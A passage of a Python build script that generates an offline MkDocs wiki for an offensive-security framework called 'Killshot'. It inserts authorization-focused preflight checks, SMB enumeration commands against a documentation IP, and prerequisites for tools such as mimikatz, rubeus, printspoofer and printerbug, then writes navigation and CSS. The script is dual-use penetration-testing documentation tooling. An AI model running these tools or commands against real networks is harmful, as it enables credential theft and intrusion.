    smb_names={e["module"] for e in smb_builtins+smb_compat}
    missing=smb_names-set(SMB_REVIEWED); extra=set(SMB_REVIEWED)-smb_names
    if missing or extra: raise RuntimeError(f"SMB reviewed mapping drift: missing={sorted(missing)} extra={sorted(extra)}")
    def operator_label(entry):
        return entry["module"]
    smb_groups={name:[] for name in SMB_REVIEWED_GROUPS}
    smb_builtin_pages=[]; smb_compatibility_pages=[]
    for entry in smb_builtins:
        rel=f"modules/killshot/{slug(entry['module'])}.md"; smb_builtin_pages.append(rel)
        smb_groups[SMB_REVIEWED[entry["module"]]].append((operator_label(entry),rel))
    for entry in smb_compat:
        rel=f"modules/native/{native_slugs[entry['module']]}.md"; smb_compatibility_pages.append(rel)
        smb_groups[SMB_REVIEWED[entry["module"]]].append((operator_label(entry),rel))
    auth_check="killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-shares execute"
    share_check="killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-dir execute --set share=SYSVOL --set folder=."
    session_check="killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M smb-sessions execute"
    inventory_check="killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M inventory execute"
    PREFLIGHT_PROFILES={
      "Enumeration & Discovery":([auth_check],"authenticated SMB reachability and the specific inventory surface returned data","authentication fails, the requested inventory source is unavailable, or discovery would exceed scope"),
      "Shares & Files":([auth_check,share_check],"the exact share/path is listed and the identity has the required read permission or write permission","the exact share/path is absent, access is denied, or read access is being mistaken for write access"),
      "Command Execution":([auth_check,inventory_check],"OS/build, current user context, service availability, and an authorized execution route are established","administrative execution is not authorized, service viability is unknown, or the host identity differs from scope"),
      "Credential Access":([auth_check,session_check,inventory_check],"current user context, privilege level, target process or credential store, and authorized collection scope are established","required privilege or process is absent, protections block safe collection, or credential access is not explicitly authorized"),
      "Kerberos":([auth_check,session_check],"domain membership, KDC reachability, clock health, and the intended logon-session or ticket context are established","the target is not domain joined, KDC or time synchronization is unavailable, or the ticket operation is outside scope"),
      "AD & Account Operations":([auth_check,session_check],"domain identity, directory reachability, and the exact account or AD object permission are confirmed","the domain context is absent, object rights are unverified, or the mutation lacks explicit authorization"),
      "Callback & Delivery":([auth_check,share_check],"authorized write access, callback routing, listener reachability, and cleanup ownership are validated","write access or callback routing is unproven, the listener is not controlled, or cleanup cannot be guaranteed"),
      "Host Survey & Privilege":([auth_check,inventory_check],"OS/build, current privileges, token rights, and required service viability match the tool prerequisites","the relevant privilege or service is absent, the OS/build is incompatible, or escalation testing is out of scope"),
      "Vulnerability Checks":([auth_check,inventory_check],"OS/build and relevant service/protocol are identified before a safe non-destructive scan","the relevant service/protocol is absent, build is not applicable, or only an unsafe exploit path is available"),
    }
    PREFLIGHT_OVERRIDES={
      "rubeus":("Kerberos profile: confirm domain membership, KDC reachability, clock health, ticket cache, and logon session context.","Do not run if no domain/Kerberos context exists or the intended logon session is not authorized."),
      "certify":("AD CS profile: enumerate each certificate authority and enabled template first; `enum_ca` evidence must show enrollment endpoints and template rights.","Do not run if no certificate authority/template is returned or enrollment rights are absent."),
      "smb-get":("File profile: enumerate the exact share/path with `smb-dir` and confirm read permission on that file before transfer.","Do not run when the exact share/path is missing or read permission is denied."),
      "mimikatz":("Credential profile: establish current user context, token privilege, target process availability, and protection state.","Do not run without explicit credential-access authorization or when required privilege/process evidence is absent."),
      "printspoofer":("Potato profile: establish OS/build, SeImpersonatePrivilege, spooler/service viability, and a controlled command outcome.","Do not run if SeImpersonatePrivilege or the required service is absent, or the OS/build is incompatible."),
      "canary":("Callback profile: validate authorized write access, callback routing, listener ownership, and deterministic cleanup.","Do not run if write access or routing is unproven, or callback infrastructure is not controlled."),
      "printerbug":("Coercion profile: identify spooler service state and the relevant RPC/SMB protocol path, then use only the safe check.","Do not run if spooler/protocol evidence is absent or the test would trigger an uncontrolled callback."),
      "add-computer":("Account profile: confirm domain context, machine-account quota, naming policy, and permission to create the exact computer account.","Do not run if machine-account quota is zero, the computer account exists, or creation is not authorized."),
    }
    def preflight(name: str) -> str:
        category=SMB_REVIEWED[name]; commands,evidence,stop=PREFLIGHT_PROFILES[category]
        detail,override_stop=PREFLIGHT_OVERRIDES.get(name,(f"Module check: correlate `{name}` prerequisites with its documented target, privilege, service, and artifact requirements.",f"Do not run `{name}` when its documented prerequisite evidence is absent."))
        command_text="\n".join(commands)
        return f"""## Enumerate before running

```bash
{command_text}
```

{detail}

**Positive evidence:** {evidence}. Positive output must identify the intended target and authorized identity, not merely show that port 445 responds.

**Stop conditions:** {override_stop} Also do not run when {stop}.

"""
    for entry,rel in zip(smb_builtins,smb_builtin_pages):
        path=OUT/rel; text=path.read_text(); text=text.replace("## Examples\n",preflight(entry["module"])+"## Examples\n",1); path.write_text(text)
    for entry,rel in zip(smb_compat,smb_compatibility_pages):
        path=OUT/rel; text=path.read_text(); text=text.replace("## Examples\n",preflight(entry["module"])+"## Examples\n",1); path.write_text(text)
    decision=["# SMB operator guide","","Use the task categories in the sidebar to select a workflow. Start with authenticated discovery, gather the prerequisite evidence described on the selected tool page, and only then run its examples.","","## Decision guide","","| Need | Category |","|---|---|",*([f"| {cat} workflow | [{cat}](../{items[0][1]}) |" for cat,items in smb_groups.items() if items]),"","Each SMB-capable built-in and runnable SMB compatibility module has one dedicated page in the nested SMB navigation. Modules unavailable through Killshot remain documented in the A-Z compatibility reference and are not presented as runnable SMB routes."]
    write("tasks/smb.md","\n".join(decision))
    smb_nav_lines=["  - SMB:","      - Overview & Decision Guide: tasks/smb.md"]
    for category,items in smb_groups.items():
        if not items: continue
        smb_nav_lines.append(f"      - {category}:")
        for label,rel in sorted(items,key=lambda x:x[0].lower()): smb_nav_lines.append(f"          - {json.dumps(label)}: {rel}")
    smb_nav="\n".join(smb_nav_lines)
    (ROOT/"mkdocs.yml").write_text(("""site_name: Killshot Wiki
site_description: Protocol and operator-task-first Killshot documentation
site_url: http://localhost:8769/
docs_dir: wiki
site_dir: site
exclude_docs: |
  README.md
  SUMMARY.md
use_directory_urls: true
theme:
  name: readthedocs
  custom_dir: theme
  highlightjs: false
  include_homepage_in_sidebar: true
extra_css:
  - assets/killshot.css
markdown_extensions:
  - fenced_code
  - tables
  - toc:
      permalink: true
nav:
  - Home: index.md
  - Getting Started:
      - Installation: getting-started/installation.md
      - CLI: getting-started/cli.md
      - Authentication: getting-started/authentication.md
  - SMB Tasks: tasks/smb.md
  - LDAP Tasks: tasks/ldap.md
  - WINRM Tasks: tasks/winrm.md
  - MSSQL Tasks: tasks/mssql.md
  - SSH Tasks: tasks/ssh.md
  - RDP Tasks: tasks/rdp.md
  - Sliver & Tunneling:
      - Sliver: execution/sliver.md
      - Ligolo: tunneling/ligolo.md
      - Chisel: tunneling/chisel.md
  - Reference Index:
      - Killshot A-Z: modules/killshot/index.md
      - Compatibility A-Z: modules/native/index.md
      - Coverage: coverage.md
""").replace("  - SMB Tasks: tasks/smb.md", smb_nav))

    assets = OUT / "assets"
    assets.mkdir(parents=True, exist_ok=True)
    # The ReadTheDocs CSS also probes legacy root-level font URLs. Ship local
    # aliases so the polished offline wiki never depends on a CDN or emits 404s.
    theme_fonts = Path("/usr/lib/python3/dist-packages/mkdocs/themes/readthedocs/css/fonts")
    font_root = OUT / "fonts"
    font_root.mkdir(parents=True, exist_ok=True)
    font_aliases = {
        "fontawesome-webfont.woff2": "fontawesome-webfont.woff2",
        "fontawesome-webfont.woff": "fontawesome-webfont.woff",
        "fontawesome-webfont.ttf": "fontawesome-webfont.woff",
        "Lato-Regular.woff2": "lato-normal.woff2",
        "Lato-Regular.ttf": "lato-normal.woff",
        "Lato-Bold.woff2": "lato-bold.woff2",
        "Lato-Bold.ttf": "lato-bold.woff",
        "RobotoSlab-Bold.woff2": "Roboto-Slab-Bold.woff2",
    }
    for alias, source_name in font_aliases.items():
        source = theme_fonts / source_name
        if source.is_file():
            shutil.copy2(source, font_root / alias)
    (assets / "killshot.css").write_text("""
/* Killshot dark terminal theme; all assets stay local. */
@font-face { font-family: "Lato"; src: url("../css/fonts/lato-normal.woff2") format("woff2"); font-weight: 400; font-display: swap; }
@font-face { font-family: "Lato"; src: url("../css/fonts/lato-bold.woff2") format("woff2"); font-weight: 700; font-display: swap; }
@font-face { font-family: "Roboto Slab"; src: url("../css/fonts/Roboto-Slab-Bold.woff2") format("woff2"); font-weight: 700; font-display: swap; }
@font-face { font-family: "FontAwesome"; src: url("../css/fonts/fontawesome-webfont.woff2") format("woff2"); font-display: block; }
:root { color-scheme: dark; }
html, body, .wy-body-for-nav, .wy-nav-content-wrap { background: #090d12 !important; color: #d7e0ea !important; font-family: "Segoe UI", Arial, sans-serif !important; }
body *, .wy-menu-vertical *, .rst-content * { font-family: inherit; }
.icon::before, [class^="icon-"]::before, [class*=" icon-"]::before { font-family: Arial, sans-serif !important; }
.wy-nav-content { background: #0d131b !important; color: #d7e0ea !important; max-width: 1120px !important; }
.wy-side-nav-search, .wy-nav-side { background: #070b10 !important; }
.wy-side-nav-search { border-bottom: 1px solid #263241; padding: 1rem !important; }
.wy-side-nav-search > a { color: #e6edf3 !important; font-size: 1.35rem !important; font-weight: 800 !important; letter-spacing: .04em; }
.wy-side-nav-search > a::after { content: "  / operator wiki"; color: #22d3ee; font-size: .64rem; font-weight: 600; text-transform: uppercase; letter-spacing: .11em; }
.wy-side-nav-search input[type="text"] { background: #0d151f !important; border: 1px solid #334155 !important; color: #e6edf3 !important; box-shadow: none !important; }
.wy-nav-side { scrollbar-color: #334155 #070b10; }
.wy-menu-vertical li.toctree-l1 > a { font-weight: 650; border-left: 3px solid transparent; }
.wy-menu-vertical li.current > a { border-left-color: #22d3ee !important; }
.wy-menu-vertical li button.toctree-expand { color: #64748b !important; }
.wy-menu-vertical li button.toctree-expand:hover { color: #22d3ee !important; }
.wy-menu-vertical a { color: #aebdca !important; }
.wy-menu-vertical a:hover { background: #121d29 !important; color: #7dd3fc !important; }
.wy-menu-vertical li.current > a,
.wy-menu-vertical li.current a { background: #111a24 !important; color: #e6edf3 !important; border-color: #263241 !important; }
.wy-menu-vertical p.caption { color: #22d3ee !important; }
h1, h2, h3, h4, h5, h6 { color: #f0f6fc !important; }
a { color: #38bdf8; }
a:visited { color: #a78bfa; }
.rst-content hr, .wy-breadcrumbs, footer { border-color: #263241 !important; color: #8fa1b3 !important; }
.rst-content blockquote, .rst-content .admonition, .rst-content .note { background: #101923 !important; border-color: #22d3ee !important; color: #c9d4df !important; }
.rst-content table.docutils { width: 100%; background: #0b1118 !important; color: #d7e0ea !important; }
.rst-content table.docutils thead, .rst-content table.docutils th { background: #16202b !important; color: #f0f6fc !important; }
.rst-content table.docutils td, .rst-content table.docutils th { border-color: #2b3948 !important; }
.rst-content table.docutils tbody tr,
.rst-content table.docutils tbody tr.row-odd,
.rst-content table.docutils tbody tr.row-even,
.rst-content table.docutils tbody tr:nth-child(odd),
.rst-content table.docutils tbody tr:nth-child(even) { background: #0b1118 !important; color: #d7e0ea !important; }
.rst-content table.docutils tbody tr:nth-child(even) { background: #101720 !important; }
.rst-content table.docutils tbody td { background: #0b1118 !important; color: #d7e0ea !important; }
/* Override ReadTheDocs' high-specificity light striped-row selector. */
.rst-content table.docutils:not(.field-list) tbody tr:nth-child(odd) td,
.rst-content table.docutils:not(.field-list) tr:nth-child(2n-1) td {
  background-color: #0b1118 !important;
  color: #d7e0ea !important;
}
.rst-content table.docutils:not(.field-list) tbody tr:nth-child(even) td,
.rst-content table.docutils:not(.field-list) tr:nth-child(2n) td {
  background-color: #101923 !important;
  color: #d7e0ea !important;
}
.rst-content table.docutils:not(.field-list) tbody tr:hover td {
  background-color: #142231 !important;
  color: #f0f6fc !important;
}
.rst-content code { color: #fbbf24 !important; background: #121a23 !important; border-color: #293646 !important; font-family: "Cascadia Code", "JetBrains Mono", Consolas, monospace !important; }
.rst-content pre, .rst-content div[class^="highlight"] { background: #05080d !important; border: 1px solid #263241 !important; border-radius: 7px !important; box-shadow: inset 3px 0 0 #22d3ee; }
.rst-content pre code, .rst-content div[class^="highlight"] pre { color: #d7e0ea !important; background: #05080d !important; border: 0 !important; font-family: "Cascadia Code", "JetBrains Mono", Consolas, monospace !important; font-variant-ligatures: none; }
/* Highlight.js/Pygments terminal palette. */
.hljs-keyword, .hljs-selector-tag, .k, .kc, .kd, .kn, .kp, .kr, .kt { color: #c084fc !important; }
.hljs-string, .hljs-attr, .s, .s1, .s2, .sa, .sb, .sc { color: #86efac !important; }
.hljs-number, .hljs-literal, .m, .mi, .mf { color: #fbbf24 !important; }
.hljs-comment, .c, .c1, .cm { color: #64748b !important; font-style: italic; }
.hljs-title, .hljs-function, .nf, .fm { color: #38bdf8 !important; }
.hljs-variable, .nv, .vc, .vg, .vi { color: #f472b6 !important; }
.btn, .btn-neutral { background: #17212c !important; color: #e6edf3 !important; border: 1px solid #334155 !important; box-shadow: none !important; }
.btn:hover, .btn-neutral:hover { background: #1e293b !important; color: #7dd3fc !important; }
.wy-breadcrumbs li:first-child { display: none !important; }
.icon-home::before, .wy-breadcrumbs li:first-child a.icon-home::before { content: none !important; }
.icon-search::before { content: "Search" !important; font-family: Arial, sans-serif !important; font-size: 11px !important; }
.icon-menu::before { content: "Menu" !important; font-family: Arial, sans-serif !important; font-size: 11px !important; }
.icon-arrow-left::before, .icon-circle-arrow-left::before, .rst-footer-buttons .icon-circle-arrow-left::before { content: "←" !important; font-family: sans-serif !important; }
.icon-arrow-right::before, .icon-circle-arrow-right::before, .rst-footer-buttons .icon-circle-arrow-right::before { content: "→" !important; font-family: sans-serif !important; }
.wy-menu-vertical li.current > a button.toctree-expand::before,
.wy-menu-vertical li.on a button.toctree-expand::before { content: "−" !important; font-family: sans-serif !important; }
.wy-menu-vertical a button.toctree-expand::before { content: "+" !important; font-family: sans-serif !important; }
""".strip() + "\n", encoding="utf-8")
    # Replace the legacy ReadTheDocs overrides with the fully local GitBook-like
    # shell assets. Keeping sources in theme/ makes visual changes reviewable.
    for source_name, output_name in (
        ("killshot.css", "killshot.css"),
        ("killshot.js", "killshot.js"),
        ("killshot-mark.svg", "killshot-mark.svg"),
    ):
        shutil.copy2(ROOT / "theme" / source_name, assets / output_name)

    manifest = {
        "kind": "killshot-native",
        "pages": len(list(OUT.rglob("*.md"))),
        "modules": len(MODULES),
        "tools": len(TOOLS),
        "potatoes": len(POTATOES),
        "compatibility_modules": len(routing),
        "individual_module_pages": len(MODULES) + len(routing),
        "source_transform": False,
        "navigation": "task-first-with-nested-smb",
        "smb_builtin_pages": smb_builtin_pages,
        "smb_compatibility_pages": smb_compatibility_pages,
        "smb_nav_tool_pages": len(smb_builtin_pages) + len(smb_compatibility_pages),
        "smb_nav_pages_total": 1 + len(smb_builtin_pages) + len(smb_compatibility_pages),
        "theme": "tokyo-night-neon-local",
        "builtins_exact_commands": builtin_audit["action_command_count"],
        "builtins_conditional_variants": sum(len(entry["conditional_variant_commands"]) for entry in builtin_audit["modules"]),
        "compatibility_runnable": runnable_compat,
        "compatibility_unavailable": len(compat_by_name) - runnable_compat,
        "compatibility_unresolved_items": len(compat_audit.get("unresolved", [])),
        "offline_assets": True,
    }
    (OUT / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(manifest))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
